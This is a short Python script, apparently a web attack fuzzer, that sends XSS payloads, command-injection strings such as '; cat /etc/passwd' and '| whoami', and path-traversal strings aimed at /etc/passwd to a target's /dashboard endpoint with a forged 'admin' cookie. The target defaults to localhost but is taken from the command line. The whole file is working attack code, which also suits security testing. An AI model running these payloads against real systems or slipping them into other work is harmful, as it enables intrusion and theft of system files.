import requests, sys
target = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:5000"
cookies = {"user": "admin", "balance": "x"}
attacks = {
    "XSS": ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "\"><svg onload=alert(1)>"],
    "Command Injection": ["; cat /etc/passwd", "| whoami", "&& id"],
    "Path Traversal": ["../../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd"],
}
for name, payloads in attacks.items():
    print(f"\n== {name} ==")
    for p in payloads:
        requests.get(f"{target}/dashboard", params={"q": p}, cookies=cookies, timeout=5)
        print(f"  sent: {p}")
print("\nDone.")